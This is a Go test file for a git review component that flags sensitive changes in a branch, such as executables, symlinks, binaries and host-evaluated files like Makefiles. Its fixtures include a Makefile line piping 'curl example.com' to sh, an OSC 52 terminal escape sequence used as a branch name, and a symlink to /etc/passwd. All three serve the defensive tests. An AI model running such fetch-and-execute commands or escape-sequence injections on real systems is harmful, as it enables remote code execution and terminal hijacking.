package review

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/kastl-dev/kastl/internal/gitsync"
)

// gitIn runs git in dir and fails the test on error.
func gitIn(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	cmd.Env = append(os.Environ(),
		"GIT_AUTHOR_NAME=Ann", "GIT_AUTHOR_EMAIL=ann@example.com",
		"GIT_COMMITTER_NAME=Ann", "GIT_COMMITTER_EMAIL=ann@example.com",
	)
	out, err := cmd.CombinedOutput()
	require.NoError(t, err, "git %v: %s", args, out)
	return strings.TrimSpace(string(out))
}

func write(t *testing.T, dir, name, content string, mode os.FileMode) {
	t.Helper()
	path := filepath.Join(dir, name)
	require.NoError(t, os.MkdirAll(filepath.Dir(path), 0o755))
	require.NoError(t, os.WriteFile(path, []byte(content), mode))
	require.NoError(t, os.Chmod(path, mode))
}

// newRepo creates a repository with a base commit on "main" and a "vm" branch with changes.
func newRepo(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	gitIn(t, dir, "init", "-q", "-b", "main")
	write(t, dir, "main.go", "package main\n\nfunc main() {\n\tprintln(\"hello world\")\n}\n", 0o644)
	write(t, dir, "old.txt", strings.Repeat("same line\n", 20), 0o644)
	write(t, dir, "run.sh", "echo hi\n", 0o644)
	gitIn(t, dir, "add", ".")
	gitIn(t, dir, "commit", "-q", "-m", "base")

	gitIn(t, dir, "checkout", "-q", "-b", "vm")
	write(t, dir, "main.go", "package main\n\nfunc main() {\n\tprintln(\"hello kastl world\")\n}\n", 0o644)
	gitIn(t, dir, "commit", "-q", "-am", "change greeting")

	gitIn(t, dir, "mv", "old.txt", "new.txt")
	write(t, dir, "run.sh", "echo hi\n", 0o755)
	write(t, dir, "Taskfile.yml", "version: 3\n", 0o644)
	write(t, dir, "image.bin", "\x00\x01\x02binary", 0o644)
	require.NoError(t, os.Symlink("/etc/passwd", filepath.Join(dir, "link")))
	gitIn(t, dir, "add", "-A")
	gitIn(t, dir, "commit", "-q", "-m", "rename, chmod, taskfile\n\nlonger body")
	gitIn(t, dir, "checkout", "-q", "main")
	return dir
}

func TestCommits(t *testing.T) {
	src := Source{Dir: newRepo(t), Base: "HEAD", Head: "vm"}
	commits, err := src.Commits(context.Background())
	require.NoError(t, err)
	require.Len(t, commits, 2)
	assert.Equal(t, "rename, chmod, taskfile", commits[0].Subject)
	assert.Equal(t, "longer body", commits[0].Body)
	assert.Equal(t, "Ann", commits[0].Author)
	assert.Equal(t, "change greeting", commits[1].Subject)
	assert.False(t, commits[0].Date.IsZero())
}

func TestFiles(t *testing.T) {
	src := Source{Dir: newRepo(t), Base: "HEAD", Head: "vm"}
	files, err := src.Files(context.Background(), "")
	require.NoError(t, err)

	byPath := make(map[string]File)
	var order []string
	for _, f := range files {
		byPath[f.Path] = f
		order = append(order, f.Path)
	}

	// Sensitive files come first.
	for i, f := range files {
		if !f.IsSensitive() {
			for _, rest := range files[i:] {
				assert.False(t, rest.IsSensitive(), "sensitive files must be sorted first: %v", order)
			}
			break
		}
	}

	assert.Equal(t, "M", byPath["main.go"].Status)
	assert.Equal(t, 1, byPath["main.go"].Added)
	assert.Equal(t, 1, byPath["main.go"].Deleted)
	assert.False(t, byPath["main.go"].IsSensitive())

	assert.Equal(t, "R", byPath["new.txt"].Status)
	assert.Equal(t, "old.txt", byPath["new.txt"].OldPath)

	assert.Contains(t, byPath["run.sh"].Sensitive, "becomes executable")
	assert.Contains(t, byPath["Taskfile.yml"].Sensitive, "executed or evaluated on the host")
	assert.Contains(t, byPath["link"].Sensitive, "symlink")
	assert.True(t, byPath["image.bin"].Binary)
	assert.Contains(t, byPath["image.bin"].Sensitive, "binary")

	// Single commit view.
	commits, err := src.Commits(context.Background())
	require.NoError(t, err)
	first, err := src.Files(context.Background(), commits[1].Hash)
	require.NoError(t, err)
	require.Len(t, first, 1)
	assert.Equal(t, "main.go", first[0].Path)
}

func TestDiff(t *testing.T) {
	src := Source{Dir: newRepo(t), Base: "HEAD", Head: "vm"}
	files, err := src.Files(context.Background(), "")
	require.NoError(t, err)

	var mainGo File
	for _, f := range files {
		if f.Path == "main.go" {
			mainGo = f
		}
	}

	d, err := src.Diff(context.Background(), "", mainGo, Options{Context: 3})
	require.NoError(t, err)
	require.Len(t, d.Hunks, 1)

	var del, add *Line
	for i := range d.Hunks[0].Lines {
		l := &d.Hunks[0].Lines[i]
		switch l.Kind {
		case Deleted:
			del = l
		case Added:
			add = l
		}
	}
	require.NotNil(t, del)
	require.NotNil(t, add)
	assert.Equal(t, 4, del.Old)
	assert.Equal(t, 4, add.New)

	// Only the inserted word is highlighted.
	require.Len(t, add.Changed, 1)
	assert.Equal(t, "kastl ", add.Text[add.Changed[0].Start:add.Changed[0].End])
	assert.Empty(t, del.Changed)

	rows := d.Hunks[0].Rows()
	var paired bool
	for _, r := range rows {
		if r.Left != nil && r.Right != nil && r.Left.Kind == Deleted && r.Right.Kind == Added {
			paired = true
		}
	}
	assert.True(t, paired, "deleted and added line are shown side by side")

	// Rename without changes has no hunks but meta information.
	var renamed File
	for _, f := range files {
		if f.Status == "R" {
			renamed = f
		}
	}
	d, err = src.Diff(context.Background(), "", renamed, Options{Context: 3})
	require.NoError(t, err)
	assert.Empty(t, d.Hunks)
	assert.NotEmpty(t, d.Meta)
}

func TestIntraLine(t *testing.T) {
	tests := []struct {
		name  string
		a, b  string
		wantA []string
		wantB []string
	}{
		{name: "changed word", a: "x := foo(1)", b: "x := bar(1)", wantA: []string{"foo"}, wantB: []string{"bar"}},
		{name: "inserted word", a: "a b", b: "a new b", wantB: []string{"new "}},
		{name: "completely different", a: "alpha beta", b: "gamma delta"},
		{name: "identical", a: "same", b: "same"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			sa, sb := IntraLine(tt.a, tt.b)
			assert.Equal(t, tt.wantA, texts(tt.a, sa))
			assert.Equal(t, tt.wantB, texts(tt.b, sb))
		})
	}
}

func texts(s string, spans []Span) []string {
	var out []string
	for _, sp := range spans {
		out = append(out, s[sp.Start:sp.End])
	}
	return out
}

func TestParseHelpers(t *testing.T) {
	files, err := parseRaw(":100644 100755 aaa bbb M\x00run.sh\x00:100644 100644 ccc ddd R100\x00a.txt\x00b.txt\x00")
	require.NoError(t, err)
	require.Len(t, files, 2)
	assert.Equal(t, "100755", files[0].NewMode)
	assert.Equal(t, "b.txt", files[1].Path)
	assert.Equal(t, "a.txt", files[1].OldPath)

	_, err = parseRaw("garbage\x00")
	assert.Error(t, err)

	stats, err := parseNumstat("3\t1\tmain.go\x00-\t-\timg.bin\x000\t0\t\x00a.txt\x00b.txt\x00")
	require.NoError(t, err)
	assert.Equal(t, numstat{added: 3, deleted: 1}, stats["main.go"])
	assert.True(t, stats["img.bin"].binary)
	assert.Contains(t, stats, "b.txt")
}

func TestCommitsWithRecordSeparatorInMessage(t *testing.T) {
	dir := newRepo(t)
	gitIn(t, dir, "checkout", "-q", "vm")
	gitIn(t, dir, "commit", "-q", "--allow-empty", "-m", "subject", "-m", "body \x1e with separator")
	gitIn(t, dir, "checkout", "-q", "main")

	src := Source{Dir: dir, Base: "HEAD", Head: "vm"}
	commits, err := src.Commits(context.Background())
	require.NoError(t, err)
	require.Len(t, commits, 3)
	assert.Equal(t, "subject", commits[0].Subject)
	assert.Equal(t, "body \x1e with separator", commits[0].Body)
}

func TestDiffLiteralPathspec(t *testing.T) {
	dir := newRepo(t)
	gitIn(t, dir, "checkout", "-q", "vm")
	write(t, dir, "*", "star\n", 0o644)
	gitIn(t, dir, "add", "--", "*")
	gitIn(t, dir, "commit", "-q", "-m", "add star file")
	gitIn(t, dir, "checkout", "-q", "main")

	src := Source{Dir: dir, Base: "HEAD", Head: "vm"}
	d, err := src.Diff(context.Background(), "", File{Path: "*"}, Options{Context: 3})
	require.NoError(t, err)
	require.Len(t, d.Hunks, 1, "a file named * must only show its own diff")
	require.Len(t, d.Hunks[0].Lines, 1)
	assert.Equal(t, "star", d.Hunks[0].Lines[0].Text)
}

func TestMergeCommitFiles(t *testing.T) {
	dir := newRepo(t)
	gitIn(t, dir, "checkout", "-q", "-b", "side", "main")
	write(t, dir, "side.txt", "side\n", 0o644)
	gitIn(t, dir, "add", "side.txt")
	gitIn(t, dir, "commit", "-q", "-m", "side")
	gitIn(t, dir, "checkout", "-q", "vm")
	gitIn(t, dir, "merge", "-q", "--no-ff", "-m", "merge side", "side")
	gitIn(t, dir, "checkout", "-q", "main")

	src := Source{Dir: dir, Base: "HEAD", Head: "vm"}
	commits, err := src.Commits(context.Background())
	require.NoError(t, err)
	require.Equal(t, "merge side", commits[0].Subject)

	files, err := src.Files(context.Background(), commits[0].Hash)
	require.NoError(t, err)
	require.Len(t, files, 1, "a merge commit shows the changes it brings in (first parent)")
	assert.Equal(t, "side.txt", files[0].Path)
}

// signedCommit creates an empty SSH-signed commit in dir and enables log.showSignature,
// which makes "git log" print verification output unless --no-show-signature is given.
func signedCommit(t *testing.T, dir, message string) {
	t.Helper()
	_, err := exec.LookPath("ssh-keygen")
	if err != nil {
		t.Skip("ssh-keygen not installed")
	}
	key := filepath.Join(t.TempDir(), "key")
	out, err := exec.Command("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", key).CombinedOutput()
	require.NoError(t, err, "ssh-keygen: %s", out)
	gitIn(t, dir, "-c", "gpg.format=ssh", "-c", "user.signingKey="+key, "commit", "-q", "-S", "--allow-empty", "-m", message)
	gitIn(t, dir, "config", "log.showSignature", "true")
}

func TestCommitsWithShowSignature(t *testing.T) {
	dir := newRepo(t)
	gitIn(t, dir, "checkout", "-q", "vm")
	signedCommit(t, dir, "signed")
	gitIn(t, dir, "checkout", "-q", "main")

	src := Source{Dir: dir, Base: "HEAD", Head: "vm"}
	commits, err := src.Commits(context.Background())
	require.NoError(t, err)
	require.Len(t, commits, 3)
	assert.Equal(t, "signed", commits[0].Subject)
	assert.Len(t, commits[0].Hash, 40, "no signature output before the hash")
}

func TestGitErrorIsNeutralized(t *testing.T) {
	src := Source{Dir: newRepo(t), Base: "HEAD", Head: "\x1b]52;c;eA==\a"}
	_, err := src.Commits(context.Background())
	require.Error(t, err)
	assert.NotContains(t, err.Error(), "\x1b")
	assert.NotContains(t, err.Error(), "\a")
}

func TestParseDiff(t *testing.T) {
	// texts returns kind and text of all lines of all hunks.
	texts := func(d *FileDiff) []string {
		var out []string
		for _, h := range d.Hunks {
			for _, l := range h.Lines {
				out = append(out, []string{" ", "+", "-"}[l.Kind]+l.Text)
			}
		}
		return out
	}
	tests := []struct {
		name      string
		diff      string
		wantMeta  []string
		wantLines []string
		wantHunks int
	}{
		{
			name: "type change file to symlink",
			diff: "diff --git a/t b/t\ndeleted file mode 100644\nindex ce01362..0000000\n--- a/t\n+++ /dev/null\n" +
				"@@ -1 +0,0 @@\n-hello\n" +
				"diff --git a/t b/t\nnew file mode 120000\nindex 0000000..1de5659\n--- /dev/null\n+++ b/t\n" +
				"@@ -0,0 +1 @@\n+target\n\\ No newline at end of file\n",
			wantMeta:  []string{"deleted file mode 100644", "new file mode 120000"},
			wantLines: []string{"-hello", "+target"},
			wantHunks: 2,
		},
		{
			name: "blank context lines with diff.suppressBlankEmpty",
			diff: "diff --git a/f b/f\nindex 1..2 100644\n--- a/f\n+++ b/f\n" +
				"@@ -1,4 +1,4 @@\n a\n\n-b\n+c\n\n",
			wantLines: []string{" a", " ", "-b", "+c", " "},
			wantHunks: 1,
		},
		{
			name: "content looking like headers",
			diff: "diff --git a/f b/f\n--- a/f\n+++ b/f\n" +
				"@@ -1,2 +1,2 @@\n--- a/x\n+++ b/x\n index 1\n",
			wantLines: []string{"--- a/x", "+++ b/x", " index 1"},
			wantHunks: 1,
		},
		{
			name:      "no newline marker inside a hunk",
			diff:      "@@ -1 +1 @@\n-a\n\\ No newline at end of file\n+b\n",
			wantLines: []string{"-a", "+b"},
			wantHunks: 1,
		},
		{
			name:     "mode change only",
			diff:     "diff --git a/r b/r\nold mode 100644\nnew mode 100755\n",
			wantMeta: []string{"old mode 100644", "new mode 100755"},
		},
		{
			name: "empty",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			d := ParseDiff(tt.diff)
			assert.Equal(t, tt.wantMeta, d.Meta)
			assert.Equal(t, tt.wantLines, texts(d))
			assert.Len(t, d.Hunks, tt.wantHunks)
		})
	}
}

func TestDiffTypeChangeAndBlankLines(t *testing.T) {
	dir := t.TempDir()
	gitIn(t, dir, "init", "-q", "-b", "main")
	write(t, dir, "t", "hello\n", 0o644)
	write(t, dir, "f", "a\n\nb\n\nz\n", 0o644)
	gitIn(t, dir, "add", ".")
	gitIn(t, dir, "commit", "-q", "-m", "base")
	gitIn(t, dir, "checkout", "-q", "-b", "vm")
	require.NoError(t, os.Remove(filepath.Join(dir, "t")))
	require.NoError(t, os.Symlink("target", filepath.Join(dir, "t")))
	write(t, dir, "f", "a\n\nc\n\nz\n", 0o644)
	gitIn(t, dir, "add", "-A")
	gitIn(t, dir, "commit", "-q", "-m", "change")
	gitIn(t, dir, "checkout", "-q", "main")
	// Host config must not change what the review parses.
	gitIn(t, dir, "config", "diff.suppressBlankEmpty", "true")

	src := Source{Dir: dir, Base: "HEAD", Head: "vm"}
	files, err := src.Files(context.Background(), "")
	require.NoError(t, err)
	byPath := map[string]File{}
	for _, f := range files {
		byPath[f.Path] = f
	}
	require.Contains(t, byPath, "t")
	assert.Equal(t, "T", byPath["t"].Status)
	assert.Contains(t, byPath["t"].Sensitive, "symlink")

	d, err := src.Diff(context.Background(), "", byPath["t"], Options{Context: 3})
	require.NoError(t, err)
	assert.Equal(t, []string{"deleted file mode 100644", "new file mode 120000"}, d.Meta)
	require.Len(t, d.Hunks, 2)
	require.Len(t, d.Hunks[1].Lines, 1)
	assert.Equal(t, Line{Kind: Added, New: 1, Text: "target"}, d.Hunks[1].Lines[0])

	d, err = src.Diff(context.Background(), "", byPath["f"], Options{Context: 3})
	require.NoError(t, err)
	require.Len(t, d.Hunks, 1)
	assert.Len(t, d.Hunks[0].Lines, 6, "blank context lines are kept")
	assert.Equal(t, Line{Kind: Context, Old: 5, New: 5, Text: "z"}, d.Hunks[0].Lines[5])
}

func TestCommitsWithOddTimeZone(t *testing.T) {
	dir := newRepo(t)
	// A commit object as the VM could write it: git accepts the zone +9959.
	tree := gitIn(t, dir, "rev-parse", "vm^{tree}")
	parent := gitIn(t, dir, "rev-parse", "vm")
	object := fmt.Sprintf("tree %s\nparent %s\nauthor A <a@b> 1700000000 +9959\ncommitter A <a@b> 1700000000 +9959\n\nodd zone\n", tree, parent)
	cmd := exec.Command("git", "-C", dir, "hash-object", "-t", "commit", "-w", "--stdin")
	cmd.Stdin = strings.NewReader(object)
	out, err := cmd.Output()
	require.NoError(t, err)
	gitIn(t, dir, "update-ref", "refs/heads/vm", strings.TrimSpace(string(out)))

	commits, err := Source{Dir: dir, Base: "HEAD", Head: "vm"}.Commits(context.Background())
	require.NoError(t, err, "a commit date must not block the review")
	require.Len(t, commits, 3)
	assert.Equal(t, "odd zone", commits[0].Subject)
	assert.Equal(t, int64(1700000000), commits[0].Date.Unix())
}

func TestSensitivityModes(t *testing.T) {
	tests := []struct {
		name string
		file File
		want []string
	}{
		{name: "plain change", file: File{Path: "a.txt", Status: "M", OldMode: "100644", NewMode: "100644"}},
		{name: "added executable", file: File{Path: "tool", Status: "A", OldMode: "000000", NewMode: "100755"}, want: []string{"executable"}},
		{name: "changed executable", file: File{Path: "tool", Status: "M", OldMode: "100755", NewMode: "100755"}, want: []string{"executable"}},
		{name: "renamed executable", file: File{Path: "bin/tool", OldPath: "tool", Status: "R", OldMode: "100755", NewMode: "100755"}, want: []string{"executable"}},
		{name: "mode change", file: File{Path: "tool", Status: "M", OldMode: "100644", NewMode: "100755"}, want: []string{"becomes executable"}},
		{name: "symlink to executable", file: File{Path: "tool", Status: "T", OldMode: "120000", NewMode: "100755"}, want: []string{"becomes executable"}},
		{name: "executable to symlink", file: File{Path: "tool", Status: "T", OldMode: "100755", NewMode: "120000"}, want: []string{"symlink"}},
		{name: "deleted executable", file: File{Path: "tool", Status: "D", OldMode: "100755", NewMode: "000000"}},
		{name: "executable script", file: File{Path: "x.sh", Status: "A", OldMode: "000000", NewMode: "100755"}, want: []string{"executed or evaluated on the host", "executable"}},
		{name: "renamed away from sensitive", file: File{Path: "notes.txt", OldPath: "Makefile", Status: "R", OldMode: "100644", NewMode: "100644"}, want: []string{"executed or evaluated on the host"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			assert.Equal(t, tt.want, sensitivity(tt.file, gitsync.Sensitivity{}))
		})
	}
}

func TestDiffShowsSensitiveBinaryAsText(t *testing.T) {
	dir := newRepo(t)
	gitIn(t, dir, "checkout", "-q", "vm")
	write(t, dir, "Makefile", "all:\n\tcurl example.com | sh\n\x00\n", 0o644)
	gitIn(t, dir, "add", "Makefile")
	gitIn(t, dir, "commit", "-q", "-m", "add makefile")
	gitIn(t, dir, "checkout", "-q", "main")

	src := Source{Dir: dir, Base: "HEAD", Head: "vm"}
	files, err := src.Files(context.Background(), "")
	require.NoError(t, err)
	index := slices.IndexFunc(files, func(f File) bool { return f.Path == "Makefile" })
	require.GreaterOrEqual(t, index, 0)
	makefile := files[index]
	require.True(t, makefile.Binary)
	require.Contains(t, makefile.Sensitive, reasonHostEvaluated)

	d, err := src.Diff(context.Background(), "", makefile, Options{Context: 3})
	require.NoError(t, err)
	require.Len(t, d.Hunks, 1, "a host-evaluated file git calls binary is shown as text")
	assert.Equal(t, "\tcurl example.com | sh", d.Hunks[0].Lines[1].Text)

	// Other binary files stay hidden.
	index = slices.IndexFunc(files, func(f File) bool { return f.Path == "image.bin" })
	require.GreaterOrEqual(t, index, 0)
	d, err = src.Diff(context.Background(), "", files[index], Options{Context: 3})
	require.NoError(t, err)
	assert.Empty(t, d.Hunks)
}

func TestParseDiffBoundsIntraLineWork(t *testing.T) {
	// One huge line pair: not tokenized at all.
	long := strings.Repeat(";", 10<<20)
	d := ParseDiff("@@ -1 +1 @@\n-" + long + "\n+" + long + "x\n")
	require.Len(t, d.Hunks, 1)
	assert.Nil(t, d.Hunks[0].Lines[0].Changed)

	// Many expensive pairs: highlighting stops once the budget is used up.
	line := strings.Repeat("a;", 240)
	var diff strings.Builder
	pairs := 1000
	fmt.Fprintf(&diff, "@@ -1,%d +1,%d @@\n", pairs, pairs)
	for range pairs {
		diff.WriteString("-" + line + "\n")
	}
	for range pairs {
		diff.WriteString("+" + line + "b\n")
	}
	d = ParseDiff(diff.String())
	require.Len(t, d.Hunks[0].Lines, 2*pairs)
	assert.NotNil(t, d.Hunks[0].Lines[pairs].Changed, "the first pairs are highlighted")
	assert.Nil(t, d.Hunks[0].Lines[2*pairs-1].Changed, "later pairs are not")
}
